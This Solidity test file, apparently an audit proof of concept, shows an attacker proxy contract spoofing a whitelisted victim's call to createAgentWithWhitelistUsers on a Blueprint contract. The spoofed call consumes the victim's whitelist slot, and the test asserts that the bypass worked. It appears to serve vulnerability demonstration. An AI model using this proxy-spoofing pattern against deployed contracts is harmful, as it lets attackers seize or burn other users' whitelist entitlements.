// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";
import "../src/BlueprintCore.sol";

interface IBlueprintWhitelist_9008_L01_r1 {
    function createAgentWithWhitelistUsers(
        bytes32 projectId,
        string memory base64Proposal,
        address privateWorkerAddress,
        string memory serverURL,
        uint256 tokenId
    ) external returns (bytes32 requestID);
}

contract AttackerProxy_9008_L01_r1 {
    function spoof(
        address blueprint,
        bytes32 projectId,
        string memory base64Proposal,
        address privateWorker,
        string memory serverURL,
        uint256 tokenId
    ) external {
        IBlueprintWhitelist_9008_L01_r1(blueprint).createAgentWithWhitelistUsers(
            projectId, base64Proposal, privateWorker, serverURL, tokenId
        );
    }
}

contract Exploit_9008_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address victim = vm.addr(0xA11CE);
        blueprint.addWhitelistAddress(victim);
        nft.mint(victim, 1);

        AttackerProxy_9008_L01_r1 proxy = new AttackerProxy_9008_L01_r1();
        _attacker(address(proxy));
        _victim(victim);

        vm.prank(victim);
        bool ok;
        try proxy.spoof(address(blueprint), projectId, "proposal", address(0), "server", 1) {
            ok = true;
        } catch {
            ok = false;
        }

        assertTrue(ok, "bypass failed");
        assertTrue(
            blueprint.whitelistUsers(victim) == BlueprintCore.Status.Pickup,
            "whitelist not consumed"
        );
    }
}
